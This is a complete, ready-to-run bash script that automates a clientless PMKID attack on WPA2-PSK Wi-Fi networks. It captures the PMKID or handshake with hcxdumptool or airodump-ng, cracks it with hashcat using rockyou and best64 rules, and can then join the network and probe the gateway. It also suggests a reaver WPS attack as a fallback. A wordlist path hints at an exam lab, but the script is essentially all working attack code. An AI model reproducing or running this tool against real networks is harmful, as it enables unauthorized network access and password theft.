#!/usr/bin/env bash
# clientless.sh - universal clientless WPA2-PSK (PMKID) attack
# Usage:  sudo bash clientless.sh <BSSID> <CH> <ESSID> [connect]
# Example: sudo bash clientless.sh F0:9F:C2:71:22:13 8 wifi-event
#          sudo bash clientless.sh F0:9F:C2:71:22:13 8 wifi-event connect
#
# Run it as a FILE (never copy-paste the body into a terminal).
# It re-execs itself with sudo, so you can call it without sudo too.

set -u

# ---- 0. become root (fixes the root-owned /tmp + Operation-not-permitted problem) ----
[ "$(id -u)" -ne 0 ] && exec sudo -E bash "$0" "$@"

BSSID="${1:?usage: clientless.sh <BSSID> <CH> <ESSID> [connect]}"
CH="${2:?need channel}"
ESSID="${3:?need ESSID}"
DO_CONNECT="${4:-}"
WORK=/tmp/clientless.$$
mkdir -p "$WORK"; trap 'rm -rf "$WORK"' EXIT
say(){ printf '\n\033[1;36m==> %s\033[0m\n' "$*"; }
die(){ printf '\n\033[1;31m[-] %s\033[0m\n' "$*"; exit 1; }

# band letter for hcxdumptool: a=2.4GHz b=5GHz c=6GHz
if [ "$CH" -le 14 ] 2>/dev/null; then BAND=a; else BAND=b; fi

# ---- 1. find a real wordlist (auto-detect + unzip, fail loudly) ----
say "Locating wordlist"
WL=""
for c in /usr/share/wordlists/rockyou.txt /home/*/exam/rockyou.txt \
         /root/rockyou.txt /home/*/rockyou.txt /usr/share/wordlists/rockyou.txt.gz ; do
  case "$c" in *.gz) [ -f "$c" ] && { gunzip -kf "$c" 2>/dev/null; c="${c%.gz}"; } ;; esac
  [ -f "$c" ] && { WL="$c"; break; }
done
[ -z "$WL" ] && WL="$(find / -name 'rockyou.txt' -size +1M 2>/dev/null | head -1)"
[ -n "$WL" ] && [ -f "$WL" ] || die "no wordlist found - put a full rockyou.txt somewhere and retry"
echo "[+] wordlist: $WL ($(wc -l < "$WL") words)"

# ---- 2. detect radios ----
say "Detecting radios"
WLANS=$(iw dev | awk '/Interface/{print $2}' | grep '^wlan' | sort -u)
MON=$(echo "$WLANS" | head -1)
STA=$(echo "$WLANS" | sed -n '2p')
[ -n "$MON" ] || die "no wlan interface found"
echo "[+] MON=$MON  STA=${STA:-<none, single-radio>}"

# ---- 3. capture PMKID (one method, chosen by radio count) + convert in place ----
HASH="$WORK/hash.22000"
if [ -n "$STA" ]; then
  say "Capture (multi-radio: airodump sniff + wpa_supplicant association)"
  ip link set "$MON" down; iw dev "$MON" set type monitor; ip link set "$MON" up
  iw dev "$MON" set channel "$CH"
  ip link set "$STA" down; iw dev "$STA" set type managed; ip link set "$STA" up
  cat > "$WORK/dummy.conf" <<EOF
network={
ssid="$ESSID"
bssid=$BSSID
psk="dummypass123"
key_mgmt=WPA-PSK
scan_ssid=1
}
EOF
  airodump-ng -c "$CH" --bssid "$BSSID" -w "$WORK/pm" --output-format pcap "$MON" \
      </dev/null >/dev/null 2>&1 &
  APID=$!; sleep 3
  for n in 1 2 3 4 5; do
    timeout 8 wpa_supplicant -i "$STA" -c "$WORK/dummy.conf" 2>&1 \
      | grep -oE 'Associated with [0-9a-f:]+'
    sleep 1
  done
  kill "$APID" 2>/dev/null; pkill -f "airodump-ng.*$WORK/pm" 2>/dev/null
  CAP="$WORK/pm-01.cap"
else
  say "Capture (single-radio: hcxdumptool 7.x, NetworkManager stopped)"
  systemctl stop NetworkManager 2>/dev/null; airmon-ng check kill >/dev/null 2>&1
  timeout 90 hcxdumptool -i "$MON" -w "$WORK/pm.pcapng" -c "${CH}${BAND}" --rds=1
  systemctl start NetworkManager --no-block 2>/dev/null
  CAP="$WORK/pm.pcapng"
fi

say "Converting capture -> hash"
[ -f "$CAP" ] || die "no capture file produced ($CAP) - AP may be out of range or on another channel"
hcxpcapngtool -o "$HASH" "$CAP" >/dev/null 2>&1
if grep -q '^WPA\*01\*' "$HASH" 2>/dev/null; then
  grep '^WPA\*01\*' "$HASH" > "$WORK/pmkid.22000"; H="$WORK/pmkid.22000"
  echo "[+] PMKID captured:"; cat "$H"
elif grep -q '^WPA\*02\*' "$HASH" 2>/dev/null; then
  H="$HASH"; echo "[+] No PMKID, but a full handshake (WPA*02*) captured - cracks the same way."
else
  die "no PMKID and no handshake from this AP -> try WPS: reaver -i $MON -b $BSSID -c $CH -K 1 -vv"
fi

# ---- 4. crack: plain rockyou, then best64 rules ----
# IMPORTANT: no other hashcat may be running, or it will refuse with "Already an instance".
pkill -9 hashcat 2>/dev/null; sleep 1
POT="$WORK/out.pot"
say "Cracking (plain $WL)"
hashcat -m 22000 "$H" "$WL" --potfile-path="$POT" --quiet 2>/dev/null
if [ ! -s "$POT" ]; then
  say "Plain exhausted - retrying with best64 rules (slow on CPU)"
  hashcat -m 22000 "$H" "$WL" -r /usr/share/hashcat/rules/best64.rule \
          --potfile-path="$POT" --quiet 2>/dev/null
fi
PSK="$(hashcat -m 22000 "$H" --show --potfile-path="$POT" 2>/dev/null | awk -F: '{print $NF}' | head -1)"

if [ -z "$PSK" ]; then
  die "not cracked with $WL (+best64). Password is a deeper mutation; needs a GPU or a bigger ruleset."
fi
printf '\n\033[1;32m[+] PASSWORD for %s = %s\033[0m\n' "$ESSID" "$PSK"

# ---- 5. optional: connect + prove ----
[ "$DO_CONNECT" = "connect" ] || { echo "(run again with 'connect' as the 4th arg to prove access)"; exit 0; }
[ -n "$STA" ] || STA="$MON"
say "Connecting on $STA and proving access"
pkill -x wpa_supplicant 2>/dev/null; sleep 1
cat > "$WORK/real.conf" <<EOF
network={
ssid="$ESSID"
bssid=$BSSID
psk="$PSK"
key_mgmt=WPA-PSK
scan_ssid=1
}
EOF
ip link set "$STA" down; iw dev "$STA" set type managed; ip link set "$STA" up
wpa_supplicant -B -i "$STA" -c "$WORK/real.conf"
for i in $(seq 1 15); do iw dev "$STA" link | grep -qi Connected && break; sleep 1; done
iw dev "$STA" link | grep -iE 'Connected|SSID|freq'
dhclient -v "$STA"
IP=$(ip -4 addr show "$STA" | grep -oE 'inet [0-9.]+' | awk '{print $2}')
[ -n "$IP" ] || die "connected but no DHCP lease"
GW=$(echo "$IP" | awk -F. '{print $1"."$2"."$3".1"}')
echo "[+] bound IP $IP ; gateway $GW"
curl --interface "$STA" -s "http://$GW/" | head -20
